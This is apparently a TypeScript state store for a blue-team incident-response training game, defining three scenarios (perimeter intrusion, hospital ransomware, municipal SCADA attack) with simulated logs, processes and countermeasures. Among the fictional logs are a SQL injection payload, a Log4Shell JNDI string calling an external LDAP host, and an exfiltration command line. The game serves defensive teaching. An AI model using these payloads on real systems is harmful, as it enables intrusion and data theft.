// src/store/defenseStore.ts
// Zustand store for Blue Team Incident Response & Defense Mode
// Manages real-time threat feed, adversary exfiltration gauge, host containment, and countermeasure execution.

import { create } from 'zustand';
import { audioSynth } from '../engine/audio';
import { getActiveCapabilities } from '../engine/modifiers/capabilities';

export interface DefenseProcess {
  pid: number;
  user: string;
  command: string;
  cpu: string;
  suspicious?: boolean;
}

export interface DefenseHost {
  id: string;
  name: string;
  ip: string;
  role: string;
  status: 'secure' | 'warning' | 'breached' | 'isolated';
  vulnerabilities: string[];
  logs: string[];
  processes: DefenseProcess[];
}

export interface DefenseIncident {
  id: string;
  timestamp: string;
  targetHost: string;
  technique: string;
  severity: 'low' | 'medium' | 'high' | 'critical';
  description: string;
  requiredAction: 'block' | 'isolate' | 'patch' | 'revoke' | 'kill';
  targetIdentifier: string; // IP, CVE, hostname, username, or PID
  resolved: boolean;
  rawLog?: string;
  mitreMitigation?: string;
  investigationHint?: string;
}

export interface DefenseScenario {
  id: string;
  title: string;
  client: string;
  difficulty: 1 | 2 | 3 | 4 | 5;
  description: string;
  threatLevel: 'low' | 'elevated' | 'critical' | 'contained' | 'compromised';
  exfiltratedDataPercent: number; // 0 - 100%
  exfiltrationRate: number; // % per second
  elapsedSeconds: number;
  timeLimitSeconds: number;
  hosts: Record<string, DefenseHost>;
  incidents: DefenseIncident[];
  actionsTaken: string[];
  mitigationScore: number;
  status: 'active' | 'victory' | 'failed';
  walkthroughAssisted?: boolean;
}

export const PRESET_SCENARIOS: Record<string, Omit<DefenseScenario, 'elapsedSeconds' | 'actionsTaken' | 'mitigationScore' | 'status'>> = {
  def_scenario_01: {
    id: 'def_scenario_01',
    title: 'OPERATION NIGHTWATCH // PERIMETER INTRUSION',
    client: 'Global Logistics Enclave',
    difficulty: 2,
    description: 'Adversary botnet has initiated an automated reconnaissance and credential attack across edge infrastructure.',
    threatLevel: 'elevated',
    exfiltratedDataPercent: 0,
    exfiltrationRate: 0.35, // ~4.5 minutes to 100% if unchecked
    timeLimitSeconds: 300,
    hosts: {
      gateway: {
        id: 'gateway',
        name: 'Perimeter Gateway',
        ip: '198.51.100.1',
        role: 'Edge Firewall & Ingress Proxy',
        status: 'warning',
        vulnerabilities: ['198.51.100.44'],
        logs: [
          '[00:00:04] fw-edge01 kernel: [UFW ALLOW] IN=eth0 SRC=10.0.1.10 DST=198.51.100.1 PROTO=TCP DPT=443',
          '[00:00:15] suricata[1842]: [1:2024001:1] ET MALWARE HTTP C2 Beacon Check-In SRC=198.51.100.44 DST=198.51.100.1:443 PROTO=TCP',
          '[00:00:19] haproxy[912]: 198.51.100.44:54192 -> c2-beacon POST /api/v1/heartbeat HTTP/1.1 200 (184 bytes)'
        ],
        processes: [
          { pid: 1, user: 'root', command: '/sbin/init', cpu: '0.1%' },
          { pid: 912, user: 'haproxy', command: '/usr/sbin/haproxy -Ws -f /etc/haproxy/haproxy.cfg', cpu: '1.4%' },
          { pid: 1842, user: 'suricata', command: '/usr/bin/suricata -c /etc/suricata/suricata.yaml', cpu: '3.2%' }
        ]
      },
      web_portal: {
        id: 'web_portal',
        name: 'Public Web Portal',
        ip: '10.0.1.10',
        role: 'Customer API & Storefront',
        status: 'breached',
        vulnerabilities: ['cve_2024_sql'],
        logs: [
          '[00:00:41] nginx-waf[2104]: POST /api/v1/auth payload="admin\' UNION SELECT username,password FROM users--" SRC=198.51.100.44',
          '[00:00:45] app-api[2210]: [CRITICAL] Unparameterized SQL query failure (cve_2024_sql) in /api/v1/auth',
          '[00:00:48] auditd[401]: SYSCALL execve cmd="mysqldump --single-transaction customers" uid=www-data'
        ],
        processes: [
          { pid: 2104, user: 'www-data', command: 'nginx: worker process', cpu: '2.1%' },
          { pid: 2210, user: 'www-data', command: '/usr/bin/node /srv/portal/server.js --module=auth-legacy (cve_2024_sql)', cpu: '14.8%', suspicious: true }
        ]
      },
      jumpbox: {
        id: 'jumpbox',
        name: 'Internal Jumpbox',
        ip: '10.0.2.15',
        role: 'Operations Administration Pivot',
        status: 'warning',
        vulnerabilities: ['jumpbox'],
        logs: [
          '[00:01:18] sshd[3102]: Accepted publickey for operator from 10.0.1.10 port 49112 ssh2 (pivoted from web_portal)',
          '[00:01:20] auditd[405]: ANOMALY lateral SSH pivot tunnel opened on jumpbox (10.0.2.15) -> internal subnet 10.0.3.0/24'
        ],
        processes: [
          { pid: 3102, user: 'root', command: 'sshd: operator [priv]', cpu: '0.4%' },
          { pid: 3188, user: 'operator', command: 'ssh -D 1080 -N 10.0.3.5', cpu: '4.6%', suspicious: true }
        ]
      },
      dc01: {
        id: 'dc01',
        name: 'Domain Controller (DC01)',
        ip: '10.0.3.5',
        role: 'Active Directory Identity Core',
        status: 'warning',
        vulnerabilities: ['admin_operator'],
        logs: [
          '[00:01:48] Security-Auditing[EventID:4624]: Logon Type 3 AccountName=admin_operator SourceIP=10.0.2.15',
          '[00:01:50] Security-Auditing[EventID:4769]: Kerberos Service Ticket RC4-HMAC requested by admin_operator (credential spray)'
        ],
        processes: [
          { pid: 612, user: 'SYSTEM', command: 'lsass.exe', cpu: '2.8%' },
          { pid: 784, user: 'NETWORK SERVICE', command: 'kdc.exe -service', cpu: '1.1%' }
        ]
      },
      vault_db: {
        id: 'vault_db',
        name: 'Customer Vault Database',
        ip: '10.0.4.50',
        role: 'Encrypted Intellectual Property',
        status: 'secure',
        vulnerabilities: ['pid_4821'],
        logs: [
          '[00:02:10] postgres[4100]: connection authorized: user=admin_operator database=customer_vault',
          '[00:02:15] edr-agent[502]: [ALERT] Unsigned staging daemon PID 4821 (/tmp/.exfil_stage) reading /var/lib/postgresql/vault_tables'
        ],
        processes: [
          { pid: 4100, user: 'postgres', command: '/usr/lib/postgresql/15/bin/postgres -D /var/lib/postgresql/15/main', cpu: '3.4%' },
          { pid: 4821, user: 'postgres', command: '/tmp/.exfil_stage --pack /var/lib/postgresql/vault_tables --dst 198.51.100.44', cpu: '68.5%', suspicious: true }
        ]
      }
    },
    incidents: [
      {
        id: 'inc_01',
        timestamp: '00:00:15',
        targetHost: 'gateway',
        technique: 'T1071.001 - Web C2 Beacon',
        severity: 'high',
        description: 'Hostile external C2 traffic originating from 198.51.100.44.',
        requiredAction: 'block',
        targetIdentifier: '198.51.100.44',
        resolved: false,
        rawLog: 'suricata[1842]: ET MALWARE HTTP C2 Beacon Check-In SRC=198.51.100.44 DST=198.51.100.1:443',
        mitreMitigation: 'MITRE D3FEND D3-NTA (Network Traffic Filtering) / CWE-284: Dropping hostile C2 IP 198.51.100.44 at the perimeter firewall severs external command-and-control callbacks.',
        investigationHint: 'Run "logs gateway" to inspect perimeter Suricata & HAProxy logs for the external C2 IP address.'
      },
      {
        id: 'inc_02',
        timestamp: '00:00:45',
        targetHost: 'web_portal',
        technique: 'T1190 - Public-Facing SQLi Vulnerability',
        severity: 'critical',
        description: 'Unauthenticated SQL injection on /api/v1/auth (CVE-2024-SQL).',
        requiredAction: 'patch',
        targetIdentifier: 'cve_2024_sql',
        resolved: false,
        rawLog: 'app-api[2210]: Unparameterized SQL query failure (cve_2024_sql) in /api/v1/auth',
        mitreMitigation: 'MITRE D3FEND D3-SU (Software Update) / CWE-89 (SQL Injection): Applying patch cve_2024_sql enforces parameterized prepared statements on /api/v1/auth, closing the initial intrusion vector.',
        investigationHint: 'Run "logs web_portal" to inspect WAF and application logs for the exploited CVE identifier.'
      },
      {
        id: 'inc_03',
        timestamp: '00:01:20',
        targetHost: 'jumpbox',
        technique: 'T1021.004 - Lateral Movement via Stolen Session',
        severity: 'high',
        description: 'Unauthorized pivot from web portal to internal jumpbox subnet.',
        requiredAction: 'isolate',
        targetIdentifier: 'jumpbox',
        resolved: false,
        rawLog: 'auditd[405]: ANOMALY lateral SSH pivot tunnel opened on jumpbox (10.0.2.15) -> internal subnet 10.0.3.0/24',
        mitreMitigation: 'MITRE D3FEND D3-NI (Network Isolation) / Zero Trust Segmentation: Quarantining jumpbox severs the unauthorized SSH SOCKS pivot between the DMZ and internal AD subnet.',
        investigationHint: 'Run "logs jumpbox" and "ps jumpbox" to verify lateral pivot activity before isolating the compromised jumpbox.'
      },
      {
        id: 'inc_04',
        timestamp: '00:01:50',
        targetHost: 'dc01',
        technique: 'T1078 - Compromised Administrator Credential',
        severity: 'critical',
        description: 'Stolen credential spray active using operator admin token.',
        requiredAction: 'revoke',
        targetIdentifier: 'admin_operator',
        resolved: false,
        rawLog: 'Security-Auditing[EventID:4769]: Kerberos Service Ticket RC4-HMAC requested by admin_operator',
        mitreMitigation: 'MITRE D3FEND D3-CRO (Credential Revocation) / CWE-287: Revoking admin_operator invalidates stolen TGT/session tokens and blocks further lateral authentication against DC01.',
        investigationHint: 'Run "logs dc01" to check Windows Security Event IDs 4624/4769 and identify the compromised account.'
      },
      {
        id: 'inc_05',
        timestamp: '00:02:15',
        targetHost: 'vault_db',
        technique: 'T1048 - Exfiltration Daemon Process',
        severity: 'critical',
        description: 'Rogue staging process PID 4821 packaging customer vault tables.',
        requiredAction: 'kill',
        targetIdentifier: '4821',
        resolved: false,
        rawLog: 'edr-agent[502]: Unsigned staging daemon PID 4821 (/tmp/.exfil_stage) reading /var/lib/postgresql/vault_tables',
        mitreMitigation: 'MITRE D3FEND D3-PT (Process Termination) / T1048 Containment: Terminating PID 4821 halts unauthorized staging of customer vault tables before egress exfiltration completes.',
        investigationHint: 'Run "ps vault_db" or "logs vault_db" to locate the suspicious high-CPU process PID.'
      }
    ]
  },
  def_scenario_02: {
    id: 'def_scenario_02',
    title: 'OPERATION AEGIS // RANSOMWARE OUTBREAK',
    client: 'St. Jude Healthcare Trust',
    difficulty: 3,
    description: 'LockBit-variant ransomware deployed on internal file servers. Isolate and terminate infection before hospitals lock out.',
    threatLevel: 'critical',
    exfiltratedDataPercent: 10,
    exfiltrationRate: 0.50,
    timeLimitSeconds: 240,
    hosts: {
      gateway: {
        id: 'gateway',
        name: 'Hospital DMZ Router',
        ip: '172.16.1.1',
        role: 'Border Gateway & VPN Concentrator',
        status: 'secure',
        vulnerabilities: ['203.0.113.88'],
        logs: [
          '[00:00:05] vpn-gw[881]: TLS handshake from 203.0.113.88 (AS-BLACKLISTED-EXIT) user=vpn_temp',
          '[00:00:10] suricata[889]: [CRITICAL] ThreatIntel match: Known LockBit affiliate C2 IP 203.0.113.88'
        ],
        processes: [
          { pid: 881, user: 'root', command: '/usr/sbin/openvpn --config /etc/openvpn/server.conf', cpu: '2.5%' },
          { pid: 889, user: 'suricata', command: '/usr/bin/suricata -i eth0', cpu: '3.0%' }
        ]
      },
      web_portal: {
        id: 'web_portal',
        name: 'Patient Telehealth Server',
        ip: '172.16.2.20',
        role: 'Public Web Application',
        status: 'warning',
        vulnerabilities: ['cve_2024_log4j'],
        logs: [
          '[00:00:26] tomcat[1420]: Header X-Api-Version: ${jndi:ldap://203.0.113.88:1389/Exploit}',
          '[00:00:30] waf-sensor[1425]: [CRITICAL] JNDI Log4Shell RCE attempt matched cve_2024_log4j on telemetry endpoint'
        ],
        processes: [
          { pid: 1420, user: 'tomcat', command: '/usr/lib/jvm/java-17/bin/java -Dlog4j2=vulnerable org.apache.catalina.startup.Bootstrap', cpu: '22.4%', suspicious: true }
        ]
      },
      jumpbox: {
        id: 'jumpbox',
        name: 'Clinical Workstation Relays',
        ip: '172.16.3.10',
        role: 'Nursing Station Workstations',
        status: 'breached',
        vulnerabilities: ['nursing_relay'],
        logs: [
          '[00:00:55] smb-audit[2910]: Lateral SMBv3 mass write \\\\nursing_relay\\ADMIN$\\locker.exe',
          '[00:01:00] edr-sensor[2915]: [CRITICAL] Ransomware worm propagating across nursing_relay (host: jumpbox)'
        ],
        processes: [
          { pid: 2910, user: 'SYSTEM', command: 'svchost.exe -k netsvcs', cpu: '1.8%' },
          { pid: 2994, user: 'SYSTEM', command: 'C:\\Windows\\Temp\\locker_spreader.exe --subnet 172.16.3.0/24', cpu: '41.2%', suspicious: true }
        ]
      },
      dc01: {
        id: 'dc01',
        name: 'Medical Identity DC',
        ip: '172.16.4.5',
        role: 'Domain Controller & Kerberos KDC',
        status: 'warning',
        vulnerabilities: ['svc_radiology'],
        logs: [
          '[00:01:28] Security-Auditing[EventID:4738]: Account svc_radiology modified with SIDHistory=S-1-5-21-...-512 (Domain Admins)',
          '[00:01:30] Security-Auditing[EventID:4672]: Special privileges assigned to logon: svc_radiology'
        ],
        processes: [
          { pid: 612, user: 'SYSTEM', command: 'lsass.exe', cpu: '3.1%' },
          { pid: 790, user: 'SYSTEM', command: 'dfsrs.exe', cpu: '1.2%' }
        ]
      },
      vault_db: {
        id: 'vault_db',
        name: 'Electronic Health Records (EHR)',
        ip: '172.16.5.100',
        role: 'Core Patient Database',
        status: 'breached',
        vulnerabilities: ['9912'],
        logs: [
          '[00:01:55] sysmon[EventID:1]: Process Create: PID 9912 C:\\ProgramData\\crypt_ehr.exe --aes256 D:\\EHR_Records',
          '[00:02:00] edr-agent[504]: [CRITICAL] High-entropy file write spike: PID 9912 encrypting /var/ehr/patient_records'
        ],
        processes: [
          { pid: 5510, user: 'mssql', command: 'sqlservr.exe -s EHRPROD', cpu: '11.4%' },
          { pid: 9912, user: 'svc_radiology', command: 'C:\\ProgramData\\crypt_ehr.exe --aes256 --threads 8', cpu: '89.7%', suspicious: true }
        ]
      }
    },
    incidents: [
      {
        id: 'inc_01',
        timestamp: '00:00:10',
        targetHost: 'gateway',
        technique: 'T1133 - External VPN Access from Blacklisted IP',
        severity: 'high',
        description: 'Ransomware affiliate session active from 203.0.113.88.',
        requiredAction: 'block',
        targetIdentifier: '203.0.113.88',
        resolved: false,
        rawLog: 'suricata[889]: ThreatIntel match: Known LockBit affiliate C2 IP 203.0.113.88',
        mitreMitigation: 'MITRE D3FEND D3-NTA (Perimeter IP Block) / T1133 Mitigation: Blocking 203.0.113.88 drops the affiliate VPN tunnel and cuts off ransomware C2 synchronization.',
        investigationHint: 'Run "logs gateway" to inspect VPN concentrator and Suricata logs for the external affiliate IP.'
      },
      {
        id: 'inc_02',
        timestamp: '00:00:30',
        targetHost: 'web_portal',
        technique: 'T1210 - Remote Code Execution (CVE-2024-LOG4J)',
        severity: 'critical',
        description: 'JNDI injection exploited in telemetry logging subsystem.',
        requiredAction: 'patch',
        targetIdentifier: 'cve_2024_log4j',
        resolved: false,
        rawLog: 'waf-sensor[1425]: JNDI Log4Shell RCE attempt matched cve_2024_log4j on telemetry endpoint',
        mitreMitigation: 'MITRE D3FEND D3-SU (Software Update) / CWE-917: Patching cve_2024_log4j disables remote JNDI class loading in log4j2 and prevents further RCE on the telehealth portal.',
        investigationHint: 'Run "logs web_portal" to inspect WAF logs and identify the Log4j CVE string.'
      },
      {
        id: 'inc_03',
        timestamp: '00:01:00',
        targetHost: 'jumpbox',
        technique: 'T1486 - Ransomware Encryption Spreader',
        severity: 'critical',
        description: 'Lateral SMB worm spreading through nursing relay hosts.',
        requiredAction: 'isolate',
        targetIdentifier: 'nursing_relay',
        resolved: false,
        rawLog: 'edr-sensor[2915]: Ransomware worm propagating across nursing_relay (host: jumpbox)',
        mitreMitigation: 'MITRE D3FEND D3-NI (Network Isolation) / T1486 Containment: Isolating the nursing_relay / jumpbox VLAN stops SMBv3 worm propagation across clinical workstations.',
        investigationHint: 'Run "logs jumpbox" and "ps jumpbox" to identify the infected clinical relay segment.'
      },
      {
        id: 'inc_04',
        timestamp: '00:01:30',
        targetHost: 'dc01',
        technique: 'T1098 - Account Manipulation (svc_radiology)',
        severity: 'high',
        description: 'Service account escalated with Domain Admin SID history.',
        requiredAction: 'revoke',
        targetIdentifier: 'svc_radiology',
        resolved: false,
        rawLog: 'Security-Auditing[EventID:4738]: Account svc_radiology modified with SIDHistory=Domain Admins',
        mitreMitigation: 'MITRE D3FEND D3-CRO (Credential Revocation) / CWE-269: Revoking svc_radiology strips unauthorized Domain Admin SID history and invalidates active Kerberos tickets.',
        investigationHint: 'Run "logs dc01" to inspect Active Directory Event ID 4738/4672 for the escalated service account.'
      },
      {
        id: 'inc_05',
        timestamp: '00:02:00',
        targetHost: 'vault_db',
        technique: 'T1486 - AES-256 Encryption Daemon PID 9912',
        severity: 'critical',
        description: 'Malicious encryption daemon PID 9912 locking database records.',
        requiredAction: 'kill',
        targetIdentifier: '9912',
        resolved: false,
        rawLog: 'edr-agent[504]: High-entropy file write spike: PID 9912 encrypting /var/ehr/patient_records',
        mitreMitigation: 'MITRE D3FEND D3-PT (Process Termination) / T1486 Ransomware Halt: Killing PID 9912 immediately stops AES-256 encryption of Electronic Health Records.',
        investigationHint: 'Run "ps vault_db" to list running processes and confirm the PID of crypt_ehr.exe.'
      }
    ]
  },
  def_scenario_03_harborview: {
    id: 'def_scenario_03_harborview',
    title: 'OPERATION HARBOR DEFENDER // SDG 11 LIFELINE CASCADE',
    client: 'Harborview Emergency Operations Center',
    difficulty: 4,
    description: 'Adversary has infiltrated Harborview Municipal Power & Water SCADA networks. Halt the cascading disruption across emergency dispatch and regional healthcare before citywide grid failure.',
    threatLevel: 'critical',
    exfiltratedDataPercent: 5,
    exfiltrationRate: 0.40,
    timeLimitSeconds: 300,
    hosts: {
      gateway: {
        id: 'gateway',
        name: 'Municipal Edge Firewall',
        ip: '192.0.2.1',
        role: 'Ingress Traffic Filter & VPN Gateway',
        status: 'warning',
        vulnerabilities: ['203.0.113.50'],
        logs: [
          '[00:00:10] fw-edge[101]: Unauthorized Modbus/TCP traffic forwarded from 203.0.113.50 to 10.10.50.12:502',
          '[00:00:15] suricata[902]: [CRITICAL] OT ICS Malicious Function Code 0x05 write coil to Substation-04'
        ],
        processes: [
          { pid: 101, user: 'root', command: '/usr/sbin/nftables', cpu: '1.2%' },
          { pid: 902, user: 'suricata', command: '/usr/bin/suricata -c /etc/suricata/ics.yaml', cpu: '4.5%' }
        ]
      },
      scada_power: {
        id: 'scada_power',
        name: 'Harborview Grid Substation Alpha',
        ip: '10.10.50.12',
        role: 'Power Distribution SCADA Controller',
        status: 'breached',
        vulnerabilities: ['cve_2024_modbus'],
        logs: [
          '[00:00:30] modbus-d[4401]: Buffer overflow condition triggered on Modbus register 40012 (cve_2024_modbus)',
          '[00:00:35] grid-breaker[4405]: [BREAKER TRIP] Feeder 4A offline. St. Jude Hospital auto-switched to backup generator'
        ],
        processes: [
          { pid: 4401, user: 'scada', command: '/opt/scada/bin/modbus-collector --port 502', cpu: '38.0%', suspicious: true }
        ]
      },
      scada_water: {
        id: 'scada_water',
        name: 'Aqueduct Pumping Station 2',
        ip: '10.10.50.25',
        role: 'Potable Water Distribution PLC',
        status: 'warning',
        vulnerabilities: ['scada_water'],
        logs: [
          '[00:01:05] plc-agent[3100]: Pressure regulator valve override command from 10.10.50.12',
          '[00:01:10] eoc-telemetry[3105]: [CASCADE WARNING] Water pressure dropping across Metro Transit and Fire Dispatch'
        ],
        processes: [
          { pid: 3100, user: 'root', command: '/usr/bin/plc-bridge --listen 10.10.50.25:102', cpu: '3.1%' },
          { pid: 3180, user: 'root', command: 'python3 /tmp/.tamper_pressure.py', cpu: '22.4%', suspicious: true }
        ]
      },
      eoc_dispatch: {
        id: 'eoc_dispatch',
        name: '911 Emergency Dispatch Core',
        ip: '10.10.99.10',
        role: 'Computer-Aided Dispatch (CAD) System',
        status: 'warning',
        vulnerabilities: ['admin_cad'],
        logs: [
          '[00:01:40] cad-auth[1801]: Privileged override token generated for user admin_cad from compromised gateway',
          '[00:01:45] cad-queue[1805]: Call routing rerouted to null trunk queue'
        ],
        processes: [
          { pid: 1801, user: 'dispatch', command: '/srv/cad/bin/cad-daemon', cpu: '5.2%' }
        ]
      },
      vault_backup: {
        id: 'vault_backup',
        name: 'Offline Municipal Lifeline Vault',
        ip: '10.10.200.5',
        role: 'Immutable Configuration Vault & Recovery Grid',
        status: 'secure',
        vulnerabilities: ['5501'],
        logs: [
          '[00:02:10] auth-audit[5500]: Unauthorized snapshot wipe attempt PID 5501 targeting municipal recovery keys'
        ],
        processes: [
          { pid: 5500, user: 'sysadmin', command: '/usr/bin/vault-server --config /etc/vault.hcl', cpu: '1.8%' },
          { pid: 5501, user: 'sysadmin', command: 'sh /tmp/.wipe_safeguard.sh', cpu: '48.9%', suspicious: true }
        ]
      }
    },
    incidents: [
      {
        id: 'inc_mun_01',
        timestamp: '00:00:15',
        targetHost: 'gateway',
        technique: 'T1071 - Malicious Modbus Ingress',
        severity: 'high',
        description: 'Hostile C2 injection targeting SCADA power grid from 203.0.113.50.',
        requiredAction: 'block',
        targetIdentifier: '203.0.113.50',
        resolved: false,
        rawLog: 'suricata[902]: OT ICS Malicious Function Code 0x05 write coil SRC=203.0.113.50',
        mitreMitigation: 'MITRE D3FEND D3-NTA: Dropping external Modbus source 203.0.113.50 protects downstream substation PLCs.',
        investigationHint: 'Run "logs gateway" to extract the external threat IP sending OT function codes.'
      },
      {
        id: 'inc_mun_02',
        timestamp: '00:00:35',
        targetHost: 'scada_power',
        technique: 'T1190 - Modbus Register Exploit',
        severity: 'critical',
        description: 'Vulnerability cve_2024_modbus exploited on Substation Alpha.',
        requiredAction: 'patch',
        targetIdentifier: 'cve_2024_modbus',
        resolved: false,
        rawLog: 'modbus-d[4401]: Buffer overflow condition triggered on Modbus register 40012 (cve_2024_modbus)',
        mitreMitigation: 'MITRE D3FEND D3-SU: Applying cve_2024_modbus patch enforces input boundary validation on Substation-04.',
        investigationHint: 'Run "logs scada_power" to identify the exploited OT vulnerability CVE.'
      },
      {
        id: 'inc_mun_03',
        timestamp: '00:01:10',
        targetHost: 'scada_water',
        technique: 'T1021.004 - Cross-Sector SCADA Pivot',
        severity: 'high',
        description: 'Compromised power network pivoting to aqueduct pressure controls.',
        requiredAction: 'isolate',
        targetIdentifier: 'scada_water',
        resolved: false,
        rawLog: 'plc-agent[3100]: Pressure regulator valve override command from 10.10.50.12',
        mitreMitigation: 'MITRE D3FEND D3-NI: Microsegmentation isolates aqueduct controls to stop multi-sector cascade to dispatch.',
        investigationHint: 'Run "logs scada_water" and isolate the compromised water host.'
      },
      {
        id: 'inc_mun_04',
        timestamp: '00:01:45',
        targetHost: 'eoc_dispatch',
        technique: 'T1078 - Hijacked Dispatch Operator',
        severity: 'critical',
        description: 'Compromised admin_cad account rerouting 911 emergency services.',
        requiredAction: 'revoke',
        targetIdentifier: 'admin_cad',
        resolved: false,
        rawLog: 'cad-auth[1801]: Privileged override token generated for user admin_cad',
        mitreMitigation: 'MITRE D3FEND D3-CRO: Revoking admin_cad restores emergency call queuing.',
        investigationHint: 'Run "logs eoc_dispatch" to inspect the compromised credential.'
      },
      {
        id: 'inc_mun_05',
        timestamp: '00:02:15',
        targetHost: 'vault_backup',
        technique: 'T1485 - Data Destruction Attempt',
        severity: 'critical',
        description: 'Rogue wipe process PID 5501 attempting to destroy immutable recovery keys.',
        requiredAction: 'kill',
        targetIdentifier: '5501',
        resolved: false,
        rawLog: 'auth-audit[5500]: Unauthorized snapshot wipe attempt PID 5501',
        mitreMitigation: 'MITRE D3FEND D3-PT: Terminating PID 5501 protects immutable municipal recovery keys.',
        investigationHint: 'Run "ps vault_backup" to identify the rogue wipe daemon PID.'
      }
    ]
  }
};

interface DefenseStoreState {
  activeScenario: DefenseScenario | null;
  lastCompletedScenario: DefenseScenario | null;
  selectedHostId: string;
  isAutoTicking: boolean;

  // Actions
  loadScenario: (scenarioId: string) => void;
  selectHost: (hostId: string) => void;
  tick: (deltaSeconds: number) => void;
  executeCountermeasure: (
    action: 'block' | 'isolate' | 'patch' | 'revoke' | 'kill',
    target: string
  ) => { success: boolean; message: string };
  reconnectHost: (hostId: string) => { success: boolean; message: string };
  inspectLogs: (hostId: string) => { success: boolean; message: string };
  inspectProcesses: (hostId: string) => { success: boolean; message: string };
  inspectIncident: (incidentId: string) => { success: boolean; message: string };
  markWalkthroughAssisted: () => void;
  resetScenario: () => void;
}

const findDefenseHost = (scenario: DefenseScenario, query: string): DefenseHost | undefined => {
  const q = query.trim().toLowerCase();
  if (!q) return undefined;
  return (
    scenario.hosts[q] ||
    Object.values(scenario.hosts).find(
      h =>
        h.id.toLowerCase() === q ||
        h.ip.toLowerCase() === q ||
        h.name.toLowerCase().includes(q) ||
        h.vulnerabilities.some(v => v.toLowerCase() === q)
    )
  );
};

const getDefaultMitigationExplanation = (action: 'block' | 'isolate' | 'patch' | 'revoke' | 'kill', target: string): string => {
  switch (action) {
    case 'block':
      return `MITRE D3FEND D3-NTA (Network Traffic Filtering): Perimeter firewall ACL dropped traffic from ${target}.`;
    case 'isolate':
      return `MITRE D3FEND D3-NI (Network Isolation): Microsegmentation quarantined ${target} to halt lateral movement.`;
    case 'patch':
      return `MITRE D3FEND D3-SU (Software Update): Remediated vulnerability ${target}, closing the exploitation path.`;
    case 'revoke':
      return `MITRE D3FEND D3-CRO (Credential Revocation): Invalidated compromised identity tokens for ${target}.`;
    case 'kill':
      return `MITRE D3FEND D3-PT (Process Termination): Terminated unauthorized process PID ${target}.`;
  }
};

export const useDefenseStore = create<DefenseStoreState>((set, get) => ({
  activeScenario: PRESET_SCENARIOS['def_scenario_01'] ? {
    ...PRESET_SCENARIOS['def_scenario_01'],
    elapsedSeconds: 0,
    actionsTaken: [],
    mitigationScore: 0,
    status: 'active',
    walkthroughAssisted: false,
    hosts: JSON.parse(JSON.stringify(PRESET_SCENARIOS['def_scenario_01'].hosts)),
    incidents: JSON.parse(JSON.stringify(PRESET_SCENARIOS['def_scenario_01'].incidents))
  } : null,
  lastCompletedScenario: null,
  selectedHostId: 'gateway',
  isAutoTicking: true,

  loadScenario: (scenarioId: string) => {
    const preset = PRESET_SCENARIOS[scenarioId] || PRESET_SCENARIOS['def_scenario_01'];
    set({
      activeScenario: {
        ...preset,
        elapsedSeconds: 0,
        actionsTaken: [],
        mitigationScore: 0,
        status: 'active',
        walkthroughAssisted: false,
        hosts: JSON.parse(JSON.stringify(preset.hosts)),
        incidents: JSON.parse(JSON.stringify(preset.incidents))
      },
      selectedHostId: Object.keys(preset.hosts)[0] || 'gateway'
    });
    audioSynth.playCommandSubmit();
  },

  selectHost: (hostId: string) => set({ selectedHostId: hostId }),

  tick: (deltaSeconds: number) => {
    const { activeScenario } = get();
    if (!activeScenario || activeScenario.status !== 'active') return;

    const remainingIncidents = activeScenario.incidents.filter(i => !i.resolved).length;
    if (remainingIncidents === 0) {
      const completed: DefenseScenario = {
        ...activeScenario,
        threatLevel: 'contained',
        status: 'victory',
        mitigationScore: activeScenario.mitigationScore + 5000
      };
      set({
        activeScenario: completed,
        lastCompletedScenario: JSON.parse(JSON.stringify(completed))
      });
      audioSynth.playObjectiveComplete();
      return;
    }

    const newElapsed = activeScenario.elapsedSeconds + deltaSeconds;
    // Exfiltration accelerates if critical threats remain, dampened by unlocked resilience skills
    const caps = getActiveCapabilities();
    const dampeningFactor = Math.max(0.2, 1 - (caps.cascadeDampening || 0));
    const activeMultiplier = (remainingIncidents >= 3 ? 1.5 : 1.0) * dampeningFactor;
    const newExfil = Math.min(100, activeScenario.exfiltratedDataPercent + (activeScenario.exfiltrationRate * deltaSeconds * activeMultiplier));

    if (newExfil >= 100 || newElapsed >= activeScenario.timeLimitSeconds) {
      const failed: DefenseScenario = {
        ...activeScenario,
        elapsedSeconds: newElapsed,
        exfiltratedDataPercent: 100,
        threatLevel: 'compromised',
        status: 'failed'
      };
      set({
        activeScenario: failed,
        lastCompletedScenario: JSON.parse(JSON.stringify(failed))
      });
      audioSynth.playAlert('critical');
      return;
    }

    // Dynamic threat level
    let threatLevel: DefenseScenario['threatLevel'] = 'elevated';
    if (newExfil > 70 || remainingIncidents >= 4) {
      threatLevel = 'critical';
    } else if (remainingIncidents === 0) {
      threatLevel = 'contained';
    }

    set({
      activeScenario: {
        ...activeScenario,
        elapsedSeconds: newElapsed,
        exfiltratedDataPercent: Number(newExfil.toFixed(1)),
        threatLevel
      }
    });
  },

  executeCountermeasure: (action, target) => {
    const { activeScenario } = get();
    if (!activeScenario || activeScenario.status !== 'active') {
      return { success: false, message: 'No active incident response engagement staged.' };
    }

    const cleanTarget = target.trim().toLowerCase();
    const matchingIncident = activeScenario.incidents.find(
      i =>
        !i.resolved &&
        i.requiredAction === action &&
        (i.targetIdentifier.toLowerCase() === cleanTarget ||
          cleanTarget.includes(i.targetIdentifier.toLowerCase()) ||
          i.targetIdentifier.toLowerCase().includes(cleanTarget) ||
          (action === 'isolate' && (i.targetHost.toLowerCase() === cleanTarget || cleanTarget.includes(i.targetHost.toLowerCase()))) ||
          (action === 'patch' && (i.targetIdentifier.toLowerCase().replace(/_/g, '-').includes(cleanTarget.replace(/_/g, '-')) || cleanTarget.replace(/_/g, '-').includes(i.targetIdentifier.toLowerCase().replace(/_/g, '-')))) ||
          (action === 'kill' && (cleanTarget.includes(i.targetIdentifier.toLowerCase()) || i.targetIdentifier.toLowerCase() === cleanTarget)))
    );

    if (matchingIncident) {
      audioSynth.playCommandSubmit();
      matchingIncident.resolved = true;

      // Update targeted host status
      const updatedHosts = { ...activeScenario.hosts };
      const host = updatedHosts[matchingIncident.targetHost];
      if (host) {
        if (action === 'isolate') {
          host.status = 'isolated';
        } else if (action === 'patch') {
          host.status = 'secure';
        } else {
          const remainingForHost = activeScenario.incidents.filter(
            i => !i.resolved && i.targetHost === matchingIncident.targetHost
          ).length;
          if (host.status === 'breached') {
            host.status = remainingForHost > 0 ? 'warning' : 'secure';
          } else if (host.status === 'warning' && remainingForHost === 0) {
            host.status = 'secure';
          }
        }
      }

      const newActions = [...activeScenario.actionsTaken, `[SUCCESS] ${action.toUpperCase()} -> ${target}`];
      const remaining = activeScenario.incidents.filter(i => !i.resolved).length;
      const points = 2500;
      const mitigationExplanation = matchingIncident.mitreMitigation || getDefaultMitigationExplanation(action, target);

      if (remaining === 0) {
